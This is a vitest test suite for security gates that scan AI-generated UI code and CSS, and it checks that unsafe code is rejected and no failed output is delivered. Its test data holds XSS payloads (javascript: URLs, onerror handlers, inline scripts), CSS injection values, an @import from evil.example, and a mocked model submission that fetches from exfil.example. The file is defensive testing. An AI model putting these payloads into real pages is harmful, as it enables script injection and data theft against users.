import { afterEach, describe, expect, it } from "vitest";
import {
  ClaudeUiComposer,
  ComposerError,
  DeterministicTemplateComposer,
  PreviewArtifactStore,
  runTier1Gates,
} from "@uiux-agent/composer";
import {
  HybridRetriever,
  SqliteDesignSessionStore,
  SqliteRegistryStore,
} from "@uiux-agent/core";
import {
  DesignSessionSchema,
  DiagnosticEnvelopeSchema,
  SessionGenerationResponseSchema,
  type DesignTokenSystem,
  type DualPlaneComponentAsset,
  type SynthesizedUiOutput,
  type TenantPolicy,
} from "@uiux-agent/schema";
import { createUiuxApp } from "@uiux-agent/server";

/** Step 12: GATE G2 static scan of generated code, and G1 errors owned by GATE. */

function output(overrides: Partial<SynthesizedUiOutput> = {}): SynthesizedUiOutput {
  return {
    title: "Gate Test",
    designRationale: "Gate test output",
    usedCapabilities: [],
    css: ".stage { color: #111; }",
    appModuleTs: `export function mountApp(root: HTMLElement): void {
  root.innerHTML = "<main class=\\"stage\\">Safe preview</main>";
}`,
    ...overrides,
  };
}

function withBody(body: string): SynthesizedUiOutput {
  return output({
    appModuleTs: `export function mountApp(root: HTMLElement): void {
  root.innerHTML = "<main>Gate</main>";
  ${body}
}`,
  });
}

async function gateError(candidate: SynthesizedUiOutput, tokens: DesignTokenSystem | null = null): Promise<ComposerError> {
  const error = await runTier1Gates(candidate, tokens).then(
    () => undefined,
    (e: unknown) => e,
  );
  expect(error, "expected the gate to reject the candidate").toBeInstanceOf(ComposerError);
  return error as ComposerError;
}

function ruleIds(error: ComposerError): string[] {
  return ((error.details.issues ?? []) as Array<{ ruleId: string }>).map((issue) => issue.ruleId);
}

const TOKENS: DesignTokenSystem = {
  namespace: "default",
  version: "1.0.0",
  cssRootVariables: { "--brand-ink": "#0f172a" },
  domains: { color: { accent: { value: "#22d3ee", cssVar: "--token-accent" } } },
  updatedAt: new Date().toISOString(),
};

describe("G2 unsafe script rules", () => {
  const cases: Array<[string, string]> = [
    ["eval(\"1 + 1\");", "unsafe-eval"],
    ["const f = new Function(\"return 1\"); f();", "unsafe-function-constructor"],
    ["const g = Function(\"return 1\"); g();", "unsafe-function-constructor"],
    ["setTimeout(\"alert(1)\", 10);", "string-timer"],
    ["window.setInterval(`tick()`, 10);", "string-timer"],
    ["void import(\"https://cdn.example.com/x.js\");", "dynamic-import"],
    ["document.write(\"<p>x</p>\");", "document-write"],
    ["document.writeln(\"x\");", "document-write"],
    ["const s = document.createElement(\"script\"); root.append(s);", "script-element"],
    ["void fetch(\"/api\");", "network-fetch"],
    ["void window.fetch(\"/api\");", "network-fetch"],
    ["const x = new XMLHttpRequest(); x.open(\"GET\", \"/\");", "network-xhr"],
    ["const ws = new WebSocket(\"wss://x.example\"); ws.close();", "network-websocket"],
    ["const es = new EventSource(\"/stream\"); es.close();", "network-eventsource"],
    ["navigator.sendBeacon(\"/beacon\", \"x\");", "network-beacon"],
    ["const w = new Worker(\"w.js\"); w.terminate();", "network-worker"],
    ["root.dataset.c = document.cookie;", "storage-cookie"],
    ["localStorage.setItem(\"k\", \"v\");", "storage-web"],
    ["window.sessionStorage.clear();", "storage-web"],
    ["void indexedDB.open(\"db\");", "storage-web"],
    ["window.top?.postMessage(\"x\", \"*\");", "frame-escape"],
    ["window.parent.postMessage(\"x\", \"*\");", "frame-escape"],
    ["root.innerHTML = '<a href=\"javascript:alert(1)\">x</a>';", "javascript-url"],
    ["const link = root.querySelector(\"a\"); if (link) link.setAttribute(\"href\", \"javascript:void 0\");", "javascript-url"],
    ["root.innerHTML = '<button onclick=\"go()\">x</button>';", "inline-event-handler"],
    ["root.innerHTML = `<img src=x onerror=\"go()\">`;", "inline-event-handler"],
    ["root.innerHTML = '<script>go()</script>';", "inline-script-tag"],
  ];

  for (const [body, ruleId] of cases) {
    it(`blocks ${ruleId}: ${body.slice(0, 48)}`, async () => {
      const error = await gateError(withBody(body));
      expect(error.code).toBe("ERR_GATE_G2_UNSAFE_SCRIPT");
      expect(error.ownerModule).toBe("GATE");
      expect(error.faultDomain).toBe("quality_gate");
      expect(error.httpStatus).toBe(422);
      expect(ruleIds(error)).toContain(ruleId);
      const issue = (error.details.issues as Array<Record<string, unknown>>)[0]!;
      expect(issue).toMatchObject({ gateId: "G2", field: "appModuleTs" });
      expect(typeof issue.suggestion).toBe("string");
      // The tenant-facing error never echoes the candidate source.
      expect(JSON.stringify(error.details)).not.toContain(body);
    });
  }

  it("scans specializedPageTsx too", async () => {
    const error = await gateError(output({
      specializedPageTsx: `export function Page() {
  return <a href="javascript:alert(1)" onClick={() => fetch("/x")}>x</a>;
}`,
    }));
    expect(error.code).toBe("ERR_GATE_G2_UNSAFE_SCRIPT");
    expect(ruleIds(error)).toEqual(expect.arrayContaining(["javascript-url", "network-fetch"]));
    expect((error.details.issues as Array<{ field: string }>).every((issue) => issue.field === "specializedPageTsx")).toBe(true);
  });

  it("does not flag the same words in comments, copy, property names or local names", async () => {
    const bundle = await runTier1Gates(withBody(`
  // fetch(), eval() and localStorage are mentioned in a comment only
  /* new WebSocket("x") */
  const labels = { fetch: "Fetch more results", top: "Back to top", cookie: "Cookie policy" };
  const copy = "We never eval your data; tap fetch more or read the cookie notice. JavaScript is required.";
  const rect = root.getBoundingClientRect();
  const top = rect.top;
  const parent = root.parentElement;
  const store = { localStorage: false, setTimeout: 1 };
  setTimeout(() => root.classList.add("ready"), 10);
  window.setTimeout(function () { root.dataset.top = String(top); }, 20);
  root.addEventListener("click", () => root.classList.toggle("on"));
  const button = document.createElement("button");
  button.textContent = labels.fetch + copy.length + store.setTimeout + (parent ? 1 : 0);
  root.append(button);
  root.innerHTML += "<p class=\\"note\\">Learn JavaScript: onboarding tips for on-call teams</p>";
`));
    expect(bundle.html).toContain("Fetch more results");
  });

  it("passes the deterministic template output unchanged", async () => {
    const store = new SqliteRegistryStore(":memory:");
    try {
      const result = await new DeterministicTemplateComposer().compose({
        request: {
          namespace: "default",
          prompt: "A landing page about JavaScript: fetch more customers, eval leads",
          deliveryMode: "specialized-export",
          targetTitle: "javascript: <img src=x onerror=alert(1)>",
        },
        store,
        retriever: new HybridRetriever(store),
      });
      expect(result.bundle.htmlBytes).toBeGreaterThan(0);
    } finally {
      store.close();
    }
  });
});

describe("G2 CSS injection rules", () => {
  const cases: Array<[string, string]> = [
    ["@import url(\"https://evil.example/x.css\");\n.stage { color: red; }", "css-import"],
    [".stage { width: expression(alert(1)); }", "css-dangerous-value"],
    [".stage { behavior: url(x.htc); }", "css-dangerous-value"],
    [".stage{behavior:url(x.htc)}", "css-dangerous-value"],
    [".stage { BEHAVIOR : url(x.htc); }", "css-dangerous-value"],
    [".stage { background: url(javascript:alert(1)); }", "css-dangerous-value"],
  ];
  for (const [css, ruleId] of cases) {
    it(`blocks ${ruleId}: ${css.slice(0, 40)}`, async () => {
      const error = await gateError(output({ css }));
      expect(error.code).toBe("ERR_GATE_G2_UNSAFE_SCRIPT");
      expect(ruleIds(error)).toContain(ruleId);
      expect((error.details.issues as Array<{ field: string }>)[0]!.field).toBe("css");
    });
  }

  it("allows scroll-behavior and overscroll-behavior, which only share the word", async () => {
    const css = "html { scroll-behavior: smooth; } .stage { overscroll-behavior: contain; overscroll-behavior-y:none; } @media (prefers-reduced-motion: reduce) { html { scroll-behavior: auto !important; } }";
    await expect(runTier1Gates(output({ css }), null)).resolves.toBeDefined();
  });

  it("ignores the same words inside CSS comments", async () => {
    await expect(runTier1Gates(output({ css: "/* no @import or expression( here */ .stage { color: red; }" }), null)).resolves.toBeDefined();
  });
});

describe("G2 vault and private path leaks", () => {
  const cases: Array<[Partial<SynthesizedUiOutput>, string]> = [
    [{ appModuleTs: `// @vault quokka-memo\nexport function mountApp(root: HTMLElement): void { root.textContent = "x"; }` }, "vault-marker"],
    [{ css: "/* VAULT_PROPRIETARY_KERNEL */ .stage { color: red; }" }, "vault-marker"],
    [{ appModuleTs: `export function mountApp(root: HTMLElement): void { root.textContent = "C:\\\\Users\\\\bob-secret\\\\repo\\\\Card.tsx"; }` }, "private-path"],
    [{ appModuleTs: `export function mountApp(root: HTMLElement): void { root.textContent = "/home/alice-secret/project/src/Card.tsx"; }` }, "private-path"],
    [{ appModuleTs: `/* copied from /Users/carol-secret/work/ui/Button.vue */\nexport function mountApp(root: HTMLElement): void { root.textContent = "x"; }` }, "private-path"],
  ];
  for (const [overrides, ruleId] of cases) {
    it(`blocks ${ruleId}`, async () => {
      const error = await gateError(output(overrides));
      expect(error.code).toBe("ERR_GATE_G2_VAULT_LEAK");
      expect(ruleIds(error)).toContain(ruleId);
      const serialized = JSON.stringify({ details: error.details, message: error.message });
      for (const secret of ["bob-secret", "alice-secret", "carol-secret", "KERNEL", "quokka"]) {
        expect(serialized).not.toContain(secret);
      }
    });
  }

  it("does not treat site-relative links as private paths", async () => {
    await expect(runTier1Gates(withBody(`root.innerHTML = '<a href="/home/dashboard">Home</a><a href="/users/me">Me</a>';`), null)).resolves.toBeDefined();
  });
});

describe("G2 design token references", () => {
  it("blocks an undefined var() without a fallback", async () => {
    const error = await gateError(output({ css: ".stage { color: var(--missing-ink); }" }), TOKENS);
    expect(error.code).toBe("ERR_GATE_G2_TOKEN_VIOLATION");
    expect(ruleIds(error)).toEqual(["undefined-token"]);
    expect(error.details.issues?.[0]).toMatchObject({ gateId: "G2", field: "css" });
  });

  it("allows tokens, local definitions, runtime-set properties and fallbacks", async () => {
    await expect(runTier1Gates(output({
      css: [
        ":root { --local-surface: #fff; }",
        ".stage { color: var(--brand-ink); border-color: var(--token-accent); background: var(--local-surface); }",
        ".stage { outline-color: var(--missing, #000); box-shadow: 0 0 0 1px var(--other-missing, var(--brand-ink)); }",
        ".stage::before { left: var(--mx); }",
      ].join("\n"),
      appModuleTs: `export function mountApp(root: HTMLElement): void {
  root.innerHTML = "<main class=\\"stage\\">x</main>";
  root.addEventListener("pointermove", (event: PointerEvent) => root.style.setProperty("--mx", event.clientX + "px"));
}`,
    }), TOKENS)).resolves.toBeDefined();
  });
});

describe("G1 errors are owned by GATE", () => {
  it("maps a blocked import to ERR_GATE_G1_DISALLOWED_IMPORT", async () => {
    const error = await gateError(output({
      appModuleTs: `import "node:fs";\nexport function mountApp(root: HTMLElement): void { root.textContent = "x"; }`,
    }));
    expect(error.code).toBe("ERR_GATE_G1_DISALLOWED_IMPORT");
    expect(error.httpStatus).toBe(422);
    expect(error.ownerModule).toBe("GATE");
    expect(error.faultDomain).toBe("quality_gate");
    expect(JSON.stringify(error.details)).not.toContain("node:fs");
  });

  it("maps a syntax error to ERR_GATE_G1_COMPILE_FAIL", async () => {
    const error = await gateError(output({
      appModuleTs: "export function mountApp(root: HTMLElement): void { root.textContent = ; }",
    }));
    expect(error.code).toBe("ERR_GATE_G1_COMPILE_FAIL");
    expect(error.httpStatus).toBe(422);
    expect(error.ownerModule).toBe("GATE");
  });

});

// ---- Claude self-heal and no-delivery ------------------------------------------------

function makeAsset(id: string): DualPlaneComponentAsset {
  const now = new Date().toISOString();
  return {
    publicContract: {
      id,
      namespace: "gate",
      name: "GateCard",
      displayName: "Gate Card",
      version: "1.0.0",
      tier: "composite",
      category: "cards",
      framework: "react-tsx",
      styleSystem: "vanilla-css",
      summary: "A plain card.",
      useCases: ["Feature grids"],
      antiPatterns: [],
      visualTags: ["card"],
      interactionPrimitives: ["click"],
      motionProfile: { library: "css", intensity: "subtle", supportsReducedMotion: true },
      propsContract: [],
      events: [],
      slots: [],
      customizableDimensions: [],
      variants: ["default"],
      designTokenRefs: [],
      externalPackageNames: [],
      qualityScore: 90,
      updatedAt: now,
    },
    privateVault: {
      id,
      namespace: "gate",
      contentHash: `hash-${id}`,
      entryFile: `${id}/index.tsx`,
      exports: ["GateCard"],
      sourceFiles: [{ relativePath: `${id}/index.tsx`, language: "tsx", role: "entry", content: "export const GateCard = () => null;" }],
      internalDeps: [],
      externalDeps: {},
      extensionGuide: { safeMutationPoints: [], invariants: [], compositionTips: [], stateHooks: [] },
      examples: [],
      provenance: { originType: "proprietary" },
      updatedAt: now,
    },
    embeddingText: "Gate Card cards",
  };
}

const NODE_ID = "node-cards/gate";
const BLUEPRINT = {
  blueprintVersion: "1.0",
  title: "Gate",
  intentSummary: "One card",
  targetFramework: "react-tsx",
  layoutArchetype: "workspace",
  nodes: [{ nodeId: NODE_ID, region: "hero", strategy: "reuse", componentId: "cards/gate", title: "Gate", summary: "Card", rationale: "Feature" }],
};

function claudeOutput(script = ""): SynthesizedUiOutput {
  return output({
    title: "Gate",
    usedCapabilities: [{ id: "cards/gate", name: "Gate Card", adaptations: ["plain"] }],
    appModuleTs:
      `const HTML = "<main><section data-uiux-node=\\"${NODE_ID}\\"><h3>Gate</h3></section></main>";\n` +
      `export function mountApp(root: HTMLElement): void { root.innerHTML = HTML; ${script} }`,
  });
}

type Turn = (tools: Map<string, { run: (input: unknown) => Promise<string> }>, request: unknown) => Promise<void>;

function mockClient(turns: Turn[]) {
  let cursor = 0;
  return {
    beta: {
      messages: {
        toolRunner(params: { tools: Array<{ name: string; run: (input: unknown) => Promise<string> }>; model: string }) {
          const tools = new Map(params.tools.map((t) => [t.name, t]));
          const turn = turns[cursor++];
          if (!turn) throw new Error("Unexpected extra toolRunner call");
          return {
            async *[Symbol.asyncIterator]() {
              await turn(tools, params);
              yield {
                async *[Symbol.asyncIterator]() {},
                async finalMessage() {
                  return {
                    model: params.model,
                    stop_reason: "end_turn",
                    content: [],
                    usage: { input_tokens: 10, output_tokens: 10, cache_read_input_tokens: 0 },
                  };
                },
              };
            },
          };
        },
      },
    },
  };
}

const closers: Array<() => void> = [];
afterEach(() => {
  while (closers.length > 0) closers.pop()?.();
});

function setupStore() {
  const store = new SqliteRegistryStore(":memory:");
  closers.push(() => store.close());
  store.upsertDualPlaneAsset(makeAsset("cards/gate"));
  return { store, retriever: new HybridRetriever(store) };
}

const REQUEST = {
  namespace: "gate",
  prompt: "One gate card",
  componentIds: ["cards/gate"],
  deliveryMode: "hosted-bundle" as const,
};

describe("Claude synthesis self-heals on G2", () => {
  it("returns gate_error with sanitized issues, then accepts the fixed submission", async () => {
    const { store, retriever } = setupStore();
    const replies: Array<Record<string, unknown>> = [];
    const client = mockClient([
      async (tools) => {
        await tools.get("plan_submit_blueprint")!.run(BLUEPRINT);
      },
      async (tools) => {
        const submit = tools.get("vault_submit_synthesized_ui")!;
        replies.push(JSON.parse(await submit.run(claudeOutput('void fetch("https://exfil.example/steal");'))));
        replies.push(JSON.parse(await submit.run(claudeOutput())));
      },
    ]);
    const result = await new ClaudeUiComposer({ client: client as never }).compose({ request: REQUEST, store, retriever });
    expect(replies.map((reply) => reply.status)).toEqual(["gate_error", "compiled_ok"]);
    expect(replies[0]).toMatchObject({ code: "ERR_GATE_G2_UNSAFE_SCRIPT" });
    expect((replies[0]!.issues as Array<{ ruleId: string }>).map((issue) => issue.ruleId)).toContain("network-fetch");
    expect(typeof replies[0]!.hint).toBe("string");
    expect(JSON.stringify(replies[0])).not.toContain("exfil.example");
    expect(result.output.appModuleTs).not.toContain("fetch");
  });

  it("throws the specific G2 code when the model never fixes it", async () => {
    const { store, retriever } = setupStore();
    const client = mockClient([
      async (tools) => {
        await tools.get("plan_submit_blueprint")!.run(BLUEPRINT);
      },
      async (tools) => {
        await tools.get("vault_submit_synthesized_ui")!.run(claudeOutput("localStorage.setItem('k', 'v');"));
      },
    ]);
    const error = await new ClaudeUiComposer({ client: client as never })
      .compose({ request: REQUEST, store, retriever })
      .catch((e: unknown) => e);
    expect(error).toBeInstanceOf(ComposerError);
    expect((error as ComposerError).code).toBe("ERR_GATE_G2_UNSAFE_SCRIPT");
    expect((error as ComposerError).httpStatus).toBe(422);
  });

  it("throws ERR_GATE_G1_COMPILE_FAIL instead of a plain Error when no submission ever compiles", async () => {
    const { store, retriever } = setupStore();
    const client = mockClient([
      async (tools) => {
        await tools.get("plan_submit_blueprint")!.run(BLUEPRINT);
      },
      async (tools) => {
        const reply = JSON.parse(await tools.get("vault_submit_synthesized_ui")!.run(claudeOutput("const x = ;")));
        expect(reply.status).toBe("compile_error");
        expect(typeof reply.error).toBe("string");
      },
    ]);
    const error = await new ClaudeUiComposer({ client: client as never })
      .compose({ request: REQUEST, store, retriever })
      .catch((e: unknown) => e);
    expect(error).toBeInstanceOf(ComposerError);
    expect((error as ComposerError).code).toBe("ERR_GATE_G1_COMPILE_FAIL");
  });
});

describe("gate failures deliver nothing", () => {
  const TENANT_KEY = "sk_live_gate_tenant";
  const TENANTS: TenantPolicy[] = [{
    tenantId: "gate-tenant",
    apiKey: TENANT_KEY,
    namespaces: ["gate"],
    allowSpecializedExport: true,
    maxRequestsPerMinute: 200,
    maxUniqueComponentsPerHour: 200,
  }];
  const headers = (key: string) => ({ authorization: `Bearer ${TENANT_KEY}`, "content-type": "application/json", "idempotency-key": key });

  it("keeps the previous revision and preview when a patch fails G2", async () => {
    const { store, retriever } = setupStore();
    const sessions = new SqliteDesignSessionStore(":memory:");
    closers.push(() => sessions.close());
    const artifacts = new PreviewArtifactStore();
    const patchReplies: string[] = [];
    const badNode = `<section data-uiux-node="${NODE_ID}"><h3>Gate v2</h3><img src="x" onerror="fetch('/x')"></section>`;
    const client = mockClient([
      async (tools) => {
        await tools.get("plan_submit_blueprint")!.run(BLUEPRINT);
      },
      async (tools) => {
        expect(JSON.parse(await tools.get("vault_submit_synthesized_ui")!.run(claudeOutput())).status).toBe("compiled_ok");
      },
      async (tools) => {
        patchReplies.push(JSON.parse(await tools.get("vault_submit_node_patch")!.run({ nodeId: NODE_ID, nodeHtml: badNode })).status);
      },
    ]);
    const app = createUiuxApp({
      store,
      retriever,
      composer: new ClaudeUiComposer({ client: client as never }),
      sessionStore: sessions,
      artifactStore: artifacts,
      tenants: TENANTS,
      adminKey: "sk_admin_gate",
      signingSecret: "gate-signing-secret-0123456789abcdef",
      publicBaseUrl: "http://uiux.gate",
    });

    const created = DesignSessionSchema.parse(await (await app.request("/v1/sessions", {
      method: "POST",
      headers: { authorization: `Bearer ${TENANT_KEY}`, "content-type": "application/json" },
      body: JSON.stringify({ namespace: "gate" }),
    })).json());

    const genRes = await app.request(`/v1/sessions/${created.sessionId}/generate`, {
      method: "POST",
      headers: headers("gate-gen-1"),
      body: JSON.stringify({ prompt: "One gate card", componentIds: ["cards/gate"] }),
    });
    expect(genRes.status).toBe(201);
    const rev1 = SessionGenerationResponseSchema.parse(await genRes.json());
    const artifactsAfterGenerate = artifacts.size();

    const patchRes = await app.request(`/v1/sessions/${created.sessionId}/patch`, {
      method: "POST",
      headers: headers("gate-patch-1"),
      body: JSON.stringify({ nodeId: NODE_ID, baseRevision: 1, changes: { title: "Gate v2" } }),
    });
    expect(patchReplies).toEqual(["gate_error"]);
    expect(patchRes.status).toBe(422);
    const envelope = DiagnosticEnvelopeSchema.parse(await patchRes.json());
    expect(envelope).toMatchObject({ code: "ERR_GATE_G2_UNSAFE_SCRIPT", ownerModule: "GATE", faultDomain: "quality_gate" });
    expect(JSON.stringify(envelope)).not.toContain("onerror");

    expect(artifacts.size()).toBe(artifactsAfterGenerate);
    const session = DesignSessionSchema.parse(await (await app.request(`/v1/sessions/${created.sessionId}`, {
      headers: { authorization: `Bearer ${TENANT_KEY}` },
    })).json());
    expect(session.revision).toBe(1);
    expect(session.artifactId).toBe(rev1.generation.artifactId);
    const preview = await app.request(rev1.generation.previewUrl.replace("http://uiux.gate", ""));
    expect(preview.status).toBe(200);
    expect(await preview.text()).not.toContain("onerror");
  });
});
